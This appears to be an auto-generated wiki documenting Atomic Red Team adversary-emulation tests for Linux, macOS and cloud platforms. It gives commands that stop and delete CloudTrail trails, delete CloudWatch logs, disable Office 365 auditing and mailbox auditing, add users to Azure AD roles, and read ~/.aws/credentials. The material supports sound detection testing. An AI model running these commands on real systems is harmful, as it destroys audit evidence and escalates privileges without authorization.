    Executor --> Elevation["Elevation Required"]
```

Sources: [atomics/T1082/T1082.yaml:1-5](), [atomics/T1113/T1113.yaml:1-3]()

## Common Executors for Unix-like Systems

Linux and macOS tests in Atomic Red Team commonly use the following executors:

| Executor | Description | Platforms |
|----------|-------------|-----------|
| `sh` | POSIX-compatible shell | Linux, macOS, FreeBSD |
| `bash` | Bash shell (with Bash-specific features) | Linux, macOS |
| `command_prompt` | For tests involving Windows tools connecting to Linux servers | Executed from Windows targeting Linux |

Sources: [atomics/T1082/T1082.yaml:107-114](), [atomics/T1113/T1113.yaml:20-25]()

## Discovery Techniques

Discovery techniques are used by adversaries to gain knowledge about the target system. Linux and macOS offer various system commands for gathering information.

### System Information Discovery

These techniques help gather basic operating system and hardware information:

```mermaid
flowchart LR
    subgraph "System Information Commands"
        uname["uname -a<br>Basic OS Info"]
        sysfiles["OS Release Files<br>/etc/os-release<br>/etc/lsb-release"]
        uptime["uptime<br>System Uptime"]
        hwinfo["Hardware Info Commands<br>system_profiler (macOS)<br>dmidecode (Linux)"]
        kernel_mods["Kernel Modules<br>lsmod<br>kmod list"]
    end
    
    subgraph "VM Detection Methods"
        product_name["Product Name Check<br>/sys/class/dmi/id/*"]
        virt_modules["VM Kernel Modules<br>vmware, vbox, xen"]
        hardware_check["Hardware Signature<br>Check"]
    end
    
    subgraph "Other Discovery"
        hostname["hostname<br>System Name"]
        env_vars["env<br>Environment Variables"]
        sip["csrutil status<br>macOS SIP Status"]
    end
    
    uname --> OS_INFO["OS Information"]
    sysfiles --> OS_INFO
    uptime --> SYS_STATUS["System Status"]
    hwinfo --> HW_INFO["Hardware Information"]
    kernel_mods --> KERNEL_INFO["Kernel Information"]
    
    product_name --> VM_DETECT["Virtual Machine Detection"]
    virt_modules --> VM_DETECT
    hardware_check --> VM_DETECT
    
    hostname --> HOST_INFO["Host Information"]
    env_vars --> ENV_INFO["Environment Information"]
    sip --> SECURITY_INFO["Security Configuration"]
```

Sources: [atomics/T1082/T1082.yaml:26-47](), [atomics/T1082/T1082.yaml:50-81](), [atomics/T1082/T1082.yaml:104-114](), [atomics/T1082/T1082.yaml:162-172](), [atomics/T1082/T1082.yaml:173-182]()

#### Example Linux System Information Discovery Commands

```bash
# Basic OS information
uname -a
cat /etc/os-release
cat /etc/lsb-release
cat /etc/redhat-release
cat /etc/issue

# Hardware and VM detection
cat /sys/class/dmi/id/product_name
cat /sys/class/dmi/id/chassis_vendor
lsmod | grep -i "vmware\|vbox\|virtualbox"
dmidecode | grep -i "vmware\|virtualbox\|qemu"

# Kernel modules
lsmod
kmod list
grep vmw /proc/modules

# System name
hostname
```

Sources: [atomics/T1082/T1082.yaml:26-47](), [atomics/T1082/T1082.yaml:50-81]()

#### Example macOS System Information Discovery Commands

```bash
# System information
system_profiler
ls -al /Applications

# Hardware information
sysctl -n hw.model

# Security configuration
csrutil status

# Environment variables
env
```

Sources: [atomics/T1082/T1082.yaml:15-25](), [atomics/T1082/T1082.yaml:173-182](), [atomics/T1082/T1082.yaml:162-172](), [atomics/T1082/T1082.yaml:516-522]()

### VM Detection Techniques

Many Linux and macOS atomic tests include methods for detecting virtualized environments, which is a common technique used by malware to avoid analysis in sandboxes:

| Detection Target | Linux Command | Purpose |
|------------------|---------------|---------|
| BIOS/Firmware | `cat /sys/class/dmi/id/bios_version` | Check for hypervisor BIOS signatures |
| Product Name | `cat /sys/class/dmi/id/product_name` | Look for VM product names |
| Chassis Vendor | `cat /sys/class/dmi/id/chassis_vendor` | Check for virtualization vendor names |
| Hardware Info | `dmidecode` | Get detailed hardware info that may reveal VM |
| Virtual Devices | `cat /proc/scsi/scsi` | Check for virtual SCSI devices |
| Kernel Modules | `lsmod \| grep -i "vbox\|vmw"` | Detect VM-specific kernel modules |
| macOS Hardware | `sysctl -n hw.model` | Get Mac hardware model, may indicate VM |

Sources: [atomics/T1082/T1082.yaml:50-81](), [atomics/T1082/T1082.yaml:83-98](), [atomics/T1082/T1082.yaml:347-357](), [atomics/T1082/T1082.yaml:516-522]()

## Collection Techniques

Collection techniques involve gathering and exfiltrating data from the target system.

### Screen Capture

Screen capture tests demonstrate different methods adversaries may use to collect visual information from the target system:

```mermaid
flowchart TD
    subgraph "Screen Capture Techniques"
        direction LR
        subgraph "macOS"
            screencapture["screencapture<br>Native macOS utility"]
            screencapture_silent["screencapture -x<br>Silent capture (no sound)"]
        end
        
        subgraph "Linux"
            xwd["xwd<br>X Window Dump"]
            xwud["xwud<br>Display X Window Dump"]
            import["import<br>ImageMagick tool"]
        end
    end
    
    screencapture --> PNG["PNG Screenshot"]
    screencapture_silent --> PNG
    
    xwd --> XWD["XWD Format Screenshot"]
    XWD --> xwud
    import --> PNG
```

Sources: [atomics/T1113/T1113.yaml:4-37](), [atomics/T1113/T1113.yaml:38-98](), [atomics/T1113/T1113.yaml:100-147]()

#### Example Screen Capture Commands

**macOS Screen Capture:**
```bash
# Standard capture (with camera shutter sound)
screencapture /tmp/screenshot.png

# Silent capture (no camera shutter sound)
screencapture -x /tmp/screenshot.png
```

Sources: [atomics/T1113/T1113.yaml:4-37]()

**Linux Screen Capture:**
```bash
# X Window Dump method
xwd -root -out /tmp/screenshot.xwd
xwud -in /tmp/screenshot.xwd  # To view the captured image

# ImageMagick method
import -window root /tmp/screenshot.png
```

Sources: [atomics/T1113/T1113.yaml:38-98](), [atomics/T1113/T1113.yaml:100-147]()

## Common Dependencies and Prerequisites

Many Linux and macOS tests require specific packages to be installed. The test definitions include commands to check for and install these dependencies.

### Example Dependencies for Screen Capture

**Linux X Windows Dependencies:**
```bash
# Check if X11 apps are installed (Red Hat based)
rpm -q xorg-x11-apps

# Install if needed
yum install -y xorg-x11-apps

# For Debian-based systems
dpkg -s x11-apps
apt-get install x11-apps
```

Sources: [atomics/T1113/T1113.yaml:38-71]()

**Linux ImageMagick Dependencies:**
```bash
# Check if import tool is available
import -help > /dev/null 2>&1

# Install if needed (Debian-based)
sudo apt install graphicsmagick-imagemagick-compat

# For FreeBSD
pkg install -y ImageMagick7
```

Sources: [atomics/T1113/T1113.yaml:111-141]()

## Execution Flow for Linux/macOS Tests

The typical execution flow for Linux and macOS atomic tests includes:

```mermaid
flowchart LR
    Start["Start Test"] --> CheckDeps["Check Dependencies"]
    CheckDeps -->|"Missing"| InstallDeps["Install Dependencies"]
    CheckDeps -->|"Satisfied"| RunTest["Run Test Command"]
    InstallDeps --> RunTest
    RunTest --> CleanUp["Run Cleanup Command"]
    CleanUp --> End["End Test"]
```

Sources: [atomics/T1082/T1082.yaml:26-49](), [atomics/T1113/T1113.yaml:38-71]()

## Executing Linux/macOS Atomic Tests

To execute a Linux or macOS atomic test, you'll typically:

1. Clone the Atomic Red Team repository
2. Navigate to the specific technique directory
3. Review the test YAML to understand prerequisites
4. Run the test command using appropriate shell (bash, sh)
5. Execute cleanup commands afterward

For example, to execute a System Information Discovery test on Linux:

```bash
# Execute a system information discovery test
uname -a >> /tmp/T1082.txt
cat /etc/os-release >> /tmp/T1082.txt
cat /tmp/T1082.txt
rm /tmp/T1082.txt  # Cleanup
```

Sources: [atomics/T1082/T1082.yaml:39-48]()

## Key Differences Between Linux and macOS Testing

While many tests work across both platforms, there are some platform-specific differences to be aware of:

| Feature | Linux | macOS |
|---------|-------|-------|
| Screen Capture | Uses X11 tools (`xwd`, `import`) | Uses `screencapture` utility |
| VM Detection | Checks kernel modules, DMI info | Uses `sysctl` and `system_profiler` |
| Security Features | Various depending on distribution | Checks System Integrity Protection (SIP) |
| Package Management | `apt`, `yum`, `dnf` depending on distro | `brew` for dependencies |
| Shell Environment | Primarily `bash` or `sh` | Primarily `bash` or `zsh` |

Sources: [atomics/T1113/T1113.yaml:4-37](), [atomics/T1113/T1113.yaml:38-98](), [atomics/T1082/T1082.yaml:173-182](), [atomics/T1082/T1082.yaml:516-522]()

## Conclusion

Linux and macOS atomic tests provide a powerful way to validate security controls on Unix-like operating systems. By simulating real adversary techniques with these atomic tests, security teams can verify their detection and prevention mechanisms are effective across different MITRE ATT&CK tactics and techniques.

Remember to execute these tests only in controlled environments with proper authorization, as they simulate actual adversary behaviors that could potentially impact system stability or security.

Sources: [atomics/T1082/T1082.yaml](), [atomics/T1113/T1113.yaml]()

---

# Page: Cloud Platform Techniques

# Cloud Platform Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1078.004/T1078.004.yaml](atomics/T1078.004/T1078.004.yaml)
- [atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf](atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf)
- [atomics/T1078.004/src/T1078.004-2/terraform.tfvars](atomics/T1078.004/src/T1078.004-2/terraform.tfvars)
- [atomics/T1098/T1098.md](atomics/T1098/T1098.md)
- [atomics/T1098/T1098.yaml](atomics/T1098/T1098.yaml)
- [atomics/T1098/src/T1098-17/T1098-17.tf](atomics/T1098/src/T1098-17/T1098-17.tf)
- [atomics/T1098/src/T1098-17/terraform.tfvars](atomics/T1098/src/T1098-17/terraform.tfvars)
- [atomics/T1485/T1485.yaml](atomics/T1485/T1485.yaml)
- [atomics/T1485/src/T1485-4/T1485-4.tf](atomics/T1485/src/T1485-4/T1485-4.tf)
- [atomics/T1485/src/T1485-4/terraform.tfvars](atomics/T1485/src/T1485-4/terraform.tfvars)
- [atomics/T1552/T1552.md](atomics/T1552/T1552.md)
- [atomics/T1552/T1552.yaml](atomics/T1552/T1552.yaml)
- [atomics/T1562.008/T1562.008.yaml](atomics/T1562.008/T1562.008.yaml)
- [atomics/T1580/T1580.yaml](atomics/T1580/T1580.yaml)

</details>



## Purpose and Scope

This document details the Atomic Red Team tests for cloud platforms including AWS, Azure, GCP, and Office 365. These tests simulate attacker techniques that target cloud infrastructure and services. The focus is on techniques such as defense evasion, account manipulation, infrastructure discovery, and resource destruction in cloud environments.

For information about local system techniques, see [Windows-specific Techniques](#4) and [Linux and macOS Techniques](#5). For information about contributing new cloud tests, see [Development and Contributions](#7).

Sources: [atomics/T1562.008/T1562.008.yaml]()</file>, [atomics/T1098/T1098.yaml]()</file>, [atomics/T1580/T1580.yaml]()</file>, [atomics/T1078.004/T1078.004.yaml]()</file>

## Cloud Platform Coverage

Atomic Red Team provides tests for multiple cloud platforms, with each platform having tests for various MITRE ATT&CK techniques. The current distribution of cloud tests covers major cloud service providers and common attack techniques.

Cloud Platform Test Distribution Diagram:
```mermaid
flowchart TD
    subgraph "Cloud Platform Tests"
        CloudTests["Cloud Platform Tests"]
    end

    subgraph "Major Cloud Providers"
        AWS["AWS"]
        Azure["Azure/Azure AD"]
        GCP["Google Cloud Platform"]
        O365["Office 365"]
    end

    subgraph "Technique Categories"
        DefenseEvasion["Defense Evasion"]
        CredentialAccess["Credential Access"]
        AccountManipulation["Account Manipulation"]
        Discovery["Infrastructure Discovery"]
        DataDestruction["Data Destruction"]
    end

    CloudTests --> AWS
    CloudTests --> Azure
    CloudTests --> GCP
    CloudTests --> O365

    AWS --> DefenseEvasion
    AWS --> CredentialAccess
    AWS --> AccountManipulation
    AWS --> Discovery

    Azure --> DefenseEvasion
    Azure --> AccountManipulation

    GCP --> DefenseEvasion
    GCP --> AccountManipulation
    GCP --> DataDestruction

    O365 --> DefenseEvasion
```

Sources: [atomics/T1562.008/T1562.008.yaml]()</file>, [atomics/T1098/T1098.yaml]()</file>, [atomics/T1580/T1580.yaml]()</file>

## Cloud Test Structure

Cloud tests in Atomic Red Team follow the same structure as other tests, with platform-specific considerations. Each test is defined in a YAML file and includes metadata, supported platforms, input arguments, dependencies, and execution commands.

```mermaid
graph TD
    subgraph "Cloud Atomic Test Structure"
        Test["Atomic Test"]
        Meta["Metadata<br>(name, description, GUID)"]
        Platforms["Supported Platforms<br>(iaas:aws, iaas:azure, iaas:gcp, office-365)"]
        Args["Input Arguments<br>(credentials, resource names)"]
        Deps["Dependencies<br>(CLI tools, auth)"]
        Exec["Executor<br>(commands to run)"]
        Cleanup["Cleanup Commands<br>(resource removal)"]
    end

    Test --> Meta
    Test --> Platforms
    Test --> Args
    Test --> Deps
    Test --> Exec
    Test --> Cleanup

    subgraph "Cloud-Specific Components"
        CLITools["Cloud CLI Tools<br>(aws, az, gcloud)"]
        Terraform["Terraform<br>(infrastructure setup)"]
        Stratus["Stratus Red Team<br>(cloud attack simulation)"]
        Authentication["Cloud Authentication<br>(credentials, profiles)"]
    end

    Deps --> CLITools
    Deps --> Terraform
    Deps --> Authentication
    Exec --> Stratus
    Exec --> CLITools
```

Sources: [atomics/T1562.008/T1562.008.yaml:3-48]()</file>, [atomics/T1098/T1098.yaml:103-129]()</file>, [atomics/T1580/T1580.yaml:4-56]()</file>

## Defense Evasion Techniques

Cloud defense evasion techniques focus on disabling or manipulating logging and monitoring services to avoid detection. These techniques are critical for attackers to maintain stealth during cloud-based operations.

### Disabling Cloud Logs

One of the most common defense evasion techniques is disabling or manipulating cloud logging services. This includes:

1. **AWS CloudTrail Manipulation**:
   - Disabling CloudTrail logging
   - Updating event selectors to exclude management events
   - Implementing short lifecycle rules for log storage

2. **Azure EventHub Deletion**:
   - Removing EventHub instances that collect and process logging data

3. **Office 365 Audit Log Disabling**:
   - Disabling unified or admin audit logs via Exchange Management Shell

4. **GCP Log Deletion**:
   - Attempting to delete activity event logs

Example test for AWS CloudTrail manipulation:
```
aws cloudtrail update-trail --name [trail-name] --s3-bucket-name [bucket-name] --is-multi-region-trail
aws cloudtrail stop-logging --name [trail-name]
aws cloudtrail delete-trail --name [trail-name]
```

Example test for disabling Office 365 audit logs:
```
Connect-ExchangeOnline -Credential $creds
Set-AdminAuditLogConfig -UnifiedAuditLogIngestionEnabled $False
```

Sources: [atomics/T1562.008/T1562.008.yaml:4-162]()</file>

### Removing Flow Logs and Monitoring

Another key defense evasion technique is removing network flow logs and other monitoring systems:

1. **AWS VPC Flow Logs Removal**:
   - Deleting VPC Flow Logs configuration to prevent network traffic monitoring

2. **AWS CloudWatch Log Group/Stream Deletion**:
   - Deleting CloudWatch log groups and streams to remove evidence

3. **Azure Event Hub Tampering**:
   - Modifying or deleting Event Hub resources that process logs

Example test for removing AWS VPC Flow Logs (using Stratus):
```
./stratus warmup aws.defense-evasion.vpc-remove-flow-logs
./stratus detonate aws.defense-evasion.vpc-remove-flow-logs --force
```

Sources: [atomics/T1562.008/T1562.008.yaml:273-327]()</file>, [atomics/T1562.008/T1562.008.yaml:328-357]()</file>

## Account Manipulation Techniques

Account manipulation techniques in cloud environments involve creating, modifying, or adding users and service principals to groups or roles to elevate privileges or maintain persistent access.

### Group and Role Assignment

Cloud platforms use roles and groups to control access. Manipulating these assignments can provide attackers with increased privileges:

1. **AWS Group Creation and User Assignment**:
   - Creating groups and adding users to gain specific permissions

2. **Azure AD Role Assignment**:
   - Adding users or service principals to privileged Azure AD roles
   - Common target roles: Global Administrator, Application Administrator

3. **Azure Subscription Role Assignment**:
   - Adding users or service principals to Azure resource roles
   - Common target roles: Owner, Contributor

4. **GCP IAM Role Creation**:
   - Creating custom IAM roles with specific permissions

Example test for adding a user to Azure AD role:
```
$user = Get-AzureADUser -Filter "DisplayName eq '[user]'"
$role = Get-AzureADDirectoryRole -Filter "DisplayName eq '[role]'"
Add-AzureADDirectoryRoleMember -ObjectId $role.ObjectId -RefObjectId $user.ObjectId
```

Cloud account manipulation technique diagram:
```mermaid
graph TD
    subgraph "Cloud Account Manipulation"
        Start["Initial Access to Cloud Account"]
        CreateGroup["Create Group/Role"]
        AddUser["Add User to Group/Role"]
        AddServicePrincipal["Add Service Principal to Role"]
        AddAppPermission["Add Permissions to Application"]
        ElevatedAccess["Gain Elevated Access"]
    end

    Start --> CreateGroup
    Start --> AddUser
    Start --> AddServicePrincipal
    Start --> AddAppPermission
    
    CreateGroup --> AddUser
    
    AddUser --> ElevatedAccess
    AddServicePrincipal --> ElevatedAccess
    AddAppPermission --> ElevatedAccess
```

Sources: [atomics/T1098/T1098.yaml:104-129]()</file>, [atomics/T1098/T1098.yaml:131-194]()</file>, [atomics/T1098/T1098.yaml:261-338]()</file>

### Application Permission Manipulation

Attackers can also manipulate application permissions in cloud environments:

1. **Azure AD Application Permission Assignment**:
   - Adding high-privilege permissions to applications
   - Target permissions: AppRoleAssignment.ReadWrite.All, RoleManagement.ReadWrite.Directory

2. **Service Principal Creation and Key Management**:
   - Creating service accounts and managing their keys for persistent access

Example test for adding permissions to an Azure AD application:
```
$aadApplication = New-AzureADApplication -DisplayName "[app-name]"
$servicePrincipal = New-AzureADServicePrincipal -AppId $aadApplication.AppId
# Add Graph API permissions
$graphSP = Get-AzureADServicePrincipal -Filter "DisplayName eq 'Microsoft Graph'"
```

Sources: [atomics/T1098/T1098.yaml:419-531]()</file>, [atomics/T1078.004/T1078.004.yaml:5-56]()</file>

## Cloud Infrastructure Discovery

Cloud infrastructure discovery techniques involve enumerating resources, permissions, and configurations in cloud environments to identify potential targets or paths for lateral movement.

### AWS Resource Enumeration

A common discovery technique in AWS environments is enumerating EC2 instances, S3 buckets, IAM roles, and other resources:

1. **EC2 Enumeration from Cloud Instance**:
   - Running API calls from an EC2 instance context
   - Targeting `sts:GetCallerIdentity`, `s3:ListBuckets`, `iam:GetAccountSummary`, etc.

2. **Security Group Enumeration**:
   - Listing EC2 security groups to identify potential network access paths

Example test for EC2 enumeration (using Stratus):
```
./stratus warmup aws.discovery.ec2-enumerate-from-instance
./stratus detonate aws.discovery.ec2-enumerate-from-instance
```

Sources: [atomics/T1580/T1580.yaml:4-56]()</file>, [atomics/T1580/T1580.yaml:58-93]()</file>

### Cloud Credential Access

Attackers may attempt to access credentials stored in cloud environments:

1. **AWS EC2 Password Data Retrieval**:
   - Trying to retrieve Windows RDP passwords from EC2 instances

Example test for retrieving EC2 password data (using Stratus):
```
./stratus warmup aws.credential-access.ec2-get-password-data
./stratus detonate aws.credential-access.ec2-get-password-data --force
```

Sources: [atomics/T1552/T1552.yaml:4-57]()</file>

## Data Destruction in Cloud Environments

Cloud data destruction techniques focus on deleting or tampering with critical cloud resources to disrupt operations or destroy evidence.

### GCP Bucket Deletion

Deleting storage buckets can disrupt operations or destroy evidence:

1. **GCP Storage Bucket Deletion**:
   - Creating and then deleting Google Cloud Storage buckets

Example test for GCP bucket deletion:
```
gcloud storage buckets delete gs://[bucket-name]
```

Sources: [atomics/T1485/T1485.yaml:70-128]()</file>

## Key Tools and Dependencies

Several specialized tools and dependencies are used to execute cloud platform techniques in Atomic Red Team:

### Stratus Red Team

Stratus Red Team is a self-contained binary for simulating attack techniques against live cloud environments. It's used in several cloud tests to create realistic attack scenarios.

Key features:
- Automates the setup and teardown of necessary cloud resources
- Simulates attack techniques with minimal configuration
- Provides consistent attack simulation across different environments

Usage example:
```
./stratus warmup [technique-id]
./stratus detonate [technique-id] --force
./stratus cleanup [technique-id]
```

Sources: [atomics/T1562.008/T1562.008.yaml:164-216]()</file>, [atomics/T1580/T1580.yaml:13-56]()</file>

### Terraform for Resource Creation

Many cloud tests use Terraform to create the necessary infrastructure before executing the tests:

1. **Resource Creation**:
   - Creating cloud resources needed for test execution
   - Examples: storage buckets, service accounts, VM instances

2. **Cleanup**:
   - Ensuring proper resource cleanup after tests complete

Example Terraform configuration:
```
resource "google_storage_bucket" "bucket" {
  name     = var.bucket_name
  location = "US"
  project  = var.project_id
}
```

Sources: [atomics/T1485/T1485.yaml:101-127]()</file>, [atomics/T1485/src/T1485-4/T1485-4.tf:10-14]()</file>, [atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf:20-31]()</file>

### Cloud CLI Tools

Cloud-specific command-line interfaces are essential for executing cloud platform techniques:

1. **AWS CLI**: Used for interacting with AWS services
2. **Azure CLI and PowerShell Modules**: Used for Azure services
3. **Google Cloud SDK**: Used for GCP services

These CLIs are common dependencies for cloud tests, as shown in this dependency check:
```
if [ -x "$(command -v gcloud)" ]; then exit 0; else exit 1; fi;
```

Authentication setup is typically required before running tests:
```
cat ~/.aws/credentials | grep "default"
```

Sources: [atomics/T1562.008/T1562.008.yaml:471-479]()</file>, [atomics/T1078.004/T1078.004.yaml:45-56]()</file>

## Cloud Test Execution Flow

The typical execution flow for cloud platform tests follows this pattern:

```mermaid
sequenceDiagram
    participant User
    participant Atomic as "Atomic Red Team"
    participant CLI as "Cloud CLI"
    participant Cloud as "Cloud Provider"
    
    User->>Atomic: Invoke test
    Atomic->>Atomic: Check dependencies
    
    alt Dependencies not met
        Atomic->>User: Request dependency installation
        User->>Atomic: Install dependencies
    end
    
    Atomic->>Atomic: Check cloud authentication
    
    alt Authentication not configured
        Atomic->>User: Request authentication setup
        User->>CLI: Configure authentication
    end
    
    alt Test requires infrastructure
        Atomic->>CLI: Run Terraform to create resources
        CLI->>Cloud: Create test resources
    end
    
    Atomic->>CLI: Execute attack commands
    CLI->>Cloud: Perform attack technique
    Cloud-->>CLI: Command results
    CLI-->>Atomic: Return results
    
    Atomic->>CLI: Run cleanup commands
    CLI->>Cloud: Remove created resources
    
    Atomic->>User: Report test results
```

Sources: [atomics/T1562.008/T1562.008.yaml:23-53]()</file>, [atomics/T1580/T1580.yaml:21-55]()</file>

## Conclusion

Cloud Platform Techniques in Atomic Red Team provide realistic simulations of attacker behaviors across AWS, Azure, GCP, and Office 365 environments. These tests help security teams validate their detection and prevention capabilities for common cloud attack techniques including defense evasion, account manipulation, discovery, and resource destruction.

The tests require appropriate cloud credentials and permissions, with careful consideration for potential impact on production environments. Using tools like Stratus Red Team and Terraform helps manage test resources effectively and ensure proper cleanup after execution.

---

# Page: Cloud Defense Evasion

# Cloud Defense Evasion

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1078.004/T1078.004.yaml](atomics/T1078.004/T1078.004.yaml)
- [atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf](atomics/T1078.004/src/T1078.004-2/T1078.004-2.tf)
- [atomics/T1078.004/src/T1078.004-2/terraform.tfvars](atomics/T1078.004/src/T1078.004-2/terraform.tfvars)
- [atomics/T1098/T1098.md](atomics/T1098/T1098.md)
- [atomics/T1098/T1098.yaml](atomics/T1098/T1098.yaml)
- [atomics/T1098/src/T1098-17/T1098-17.tf](atomics/T1098/src/T1098-17/T1098-17.tf)
- [atomics/T1098/src/T1098-17/terraform.tfvars](atomics/T1098/src/T1098-17/terraform.tfvars)
- [atomics/T1485/T1485.yaml](atomics/T1485/T1485.yaml)
- [atomics/T1485/src/T1485-4/T1485-4.tf](atomics/T1485/src/T1485-4/T1485-4.tf)
- [atomics/T1485/src/T1485-4/terraform.tfvars](atomics/T1485/src/T1485-4/terraform.tfvars)
- [atomics/T1552/T1552.md](atomics/T1552/T1552.md)
- [atomics/T1552/T1552.yaml](atomics/T1552/T1552.yaml)
- [atomics/T1562.008/T1562.008.yaml](atomics/T1562.008/T1562.008.yaml)
- [atomics/T1580/T1580.yaml](atomics/T1580/T1580.yaml)

</details>



Cloud Defense Evasion refers to techniques used by adversaries to disable, modify, or delete cloud-based defense mechanisms that might detect or prevent their malicious activities. This page documents the implementation of cloud defense evasion tests within Atomic Red Team for AWS, Azure, GCP, and Office 365 environments. These tests primarily fall under MITRE ATT&CK technique T1562.008 (Impair Defenses: Disable Cloud Logs).

For information about related cloud attacks such as account manipulation, see [Cloud Account Manipulation](#6.2) or for credential access in cloud environments, see [Unsecured Credentials](#T1552).

## Overview of Cloud Defense Evasion Techniques

Defense evasion in cloud environments typically focuses on log manipulation, audit control modification, and monitoring service disruption. Adversaries target these mechanisms to operate undetected for extended periods.

### Cloud Defense Evasion Taxonomy

```mermaid
flowchart TD
    subgraph "Cloud Defense Evasion T1562.008"
        CloudDefenseEvasion["Cloud Defense Evasion"]
        DisableCloudLogs["Disable Cloud Logs"]
        
        CloudDefenseEvasion --> DisableCloudLogs
        
        subgraph "AWS Evasion Techniques"
            CloudTrailChanges["CloudTrail Changes"]
            CloudTrailEventSelectors["CloudTrail Event Selectors"]
            CloudTrailLifecycle["CloudTrail S3 Lifecycle Rules"]
            RemoveVPCFlowLogs["Remove VPC Flow Logs"]
            DeleteCloudWatchLogs["Delete CloudWatch Logs"]
        end
        
        subgraph "Azure Evasion Techniques"
            EventHubDeletion["EventHub Deletion"]
        end
        
        subgraph "Office 365 Evasion Techniques"
            DisableExchangeAudit["Disable Exchange Audit"]
            SetAuditBypass["Set Audit Bypass for Mailbox"]
        end
        
        subgraph "GCP Evasion Techniques"
            DeleteActivityEventLog["Delete Activity Event Log"]
        end
        
        DisableCloudLogs --> CloudTrailChanges
        DisableCloudLogs --> CloudTrailEventSelectors
        DisableCloudLogs --> CloudTrailLifecycle
        DisableCloudLogs --> RemoveVPCFlowLogs
        DisableCloudLogs --> DeleteCloudWatchLogs
        DisableCloudLogs --> EventHubDeletion
        DisableCloudLogs --> DisableExchangeAudit
        DisableCloudLogs --> SetAuditBypass
        DisableCloudLogs --> DeleteActivityEventLog
    end
```

Sources: [atomics/T1562.008/T1562.008.yaml:1-477]()

## Implementation Details by Cloud Provider

### AWS Defense Evasion Techniques

AWS defense evasion tests focus on manipulating CloudTrail logs, VPC Flow Logs, and CloudWatch logs. The repository includes several implementation approaches:

1. **Direct AWS CLI Commands**: Use AWS CLI commands to manipulate CloudTrail, CloudWatch, and other logging mechanisms
2. **Stratus Red Team**: Leverage the Stratus Red Team tool for simulated attacks against AWS environments

```mermaid
flowchart LR
    subgraph "AWS Defense Evasion Flow"
        Start["Test Execution"] --> AWSDependencies["Check AWS Credentials"]
        AWSDependencies --> ExecuteEvasion["Execute Evasion Technique"]
        ExecuteEvasion --> Cleanup["Cleanup Resources"]
        
        subgraph "CloudTrail Manipulation"
            CT1["Create CloudTrail"]
            CT2["Update CloudTrail Configuration"]
            CT3["Stop CloudTrail Logging"]
            CT4["Delete CloudTrail"]
            
            CT1 --> CT2 --> CT3 --> CT4
        end
        
        subgraph "CloudWatch Manipulation"
            CW1["Create Log Group"]
            CW2["Delete Log Group"]
            CW3["Create Log Stream"]
            CW4["Delete Log Stream"]
            
            CW1 --> CW3 --> CW4 --> CW2
        end
        
        ExecuteEvasion --> CloudTrail["CloudTrail Manipulation"]
        ExecuteEvasion --> CloudWatch["CloudWatch Manipulation"]
    end
```

Sources: [atomics/T1562.008/T1562.008.yaml:4-49](), [atomics/T1562.008/T1562.008.yaml:164-216](), [atomics/T1562.008/T1562.008.yaml:219-272](), [atomics/T1562.008/T1562.008.yaml:274-327](), [atomics/T1562.008/T1562.008.yaml:329-357](), [atomics/T1562.008/T1562.008.yaml:360-397]()

#### AWS CloudTrail Manipulation

The primary AWS CloudTrail manipulation test creates a new CloudTrail, then performs a sequence of actions to disable it:

```
aws cloudtrail update-trail --name #{cloudtrail_name} --s3-bucket-name #{s3_bucket_name}  --is-multi-region-trail --region #{region}
aws cloudtrail stop-logging --name #{cloudtrail_name} --region #{region}
aws cloudtrail delete-trail --name #{cloudtrail_name} --region #{region}
```

This test requires:
- AWS CLI installed and configured
- Terraform for setting up the test environment
- AWS credentials with appropriate permissions

Sources: [atomics/T1562.008/T1562.008.yaml:4-52]()

#### Stratus-Based AWS Defense Evasion Tests

Several tests use the Stratus Red Team tool to simulate sophisticated defense evasion scenarios:

1. **CloudTrail Event Selectors**: Disables specific management event logging in CloudTrail
2. **S3 Lifecycle Rules for CloudTrail**: Sets short retention policies (1 day) for CloudTrail logs
3. **VPC Flow Logs Removal**: Removes network traffic logging

Example command structure for Stratus-based tests:
```
./stratus warmup aws.defense-evasion.<technique>
./stratus detonate aws.defense-evasion.<technique> --force
```

Sources: [atomics/T1562.008/T1562.008.yaml:164-216](), [atomics/T1562.008/T1562.008.yaml:219-272](), [atomics/T1562.008/T1562.008.yaml:274-327]()

#### AWS CloudWatch Log Manipulation

Two tests focus on CloudWatch logs manipulation:

1. **CloudWatch Log Group Deletion**:
   ```
   aws logs create-log-group --log-group-name #{cloudwatch_log_group_name} --region #{region} --output json
   aws logs delete-log-group --log-group-name #{cloudwatch_log_group_name} --region #{region} --output json
   ```

2. **CloudWatch Log Stream Deletion**:
   ```
   aws logs create-log-group --log-group-name #{cloudwatch_log_group_name} --region #{region} --output json
   aws logs create-log-stream --log-group-name #{cloudwatch_log_group_name} --log-stream-name #{cloudwatch_log_stream_name}
   aws logs delete-log-stream --log-group-name #{cloudwatch_log_group_name} --log-stream-name #{cloudwatch_log_stream_name}
   aws logs delete-log-group --log-group-name #{cloudwatch_log_group_name} --region #{region} --output json
   ```

Sources: [atomics/T1562.008/T1562.008.yaml:329-357](), [atomics/T1562.008/T1562.008.yaml:360-397]()

### Azure and Office 365 Defense Evasion

Azure and Office 365 evasion techniques focus on disabling audit logging and manipulating event monitoring.

#### Azure EventHub Deletion

The test simulates deleting an Azure EventHub, which is used for event processing and log ingestion:

```powershell
$secure_pwd = "#{password}" | ConvertTo-SecureString -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential -ArgumentList "#{username}", $secure_pwd
Connect-AzureAD -Credential $creds
Remove-AzEventHub -ResourceGroupName #{resource_group} -Namespace #{name_space_name} -Name #{event_hub_name}
```

Prerequisites:
- Azure PowerShell module
- Valid Azure credentials
- Terraform for resource creation

Sources: [atomics/T1562.008/T1562.008.yaml:54-122]()

#### Office 365 Audit Logging Manipulation

Two Office 365 tests focus on disabling audit logging:

1. **Exchange Audit Log Disabling**:
   ```powershell
   Connect-ExchangeOnline -Credential $creds
   Set-AdminAuditLogConfig -UnifiedAuditLogIngestionEnabled $False
   ```

2. **Mailbox Audit Bypass**:
   ```powershell
   Connect-ExchangeOnline -Credential $creds
   Set-MailboxAuditBypassAssociation -Identity "#{target_email}" -AuditBypassEnabled $true
   ```

Both tests require the ExchangeOnlineManagement PowerShell module and valid Office 365 credentials.

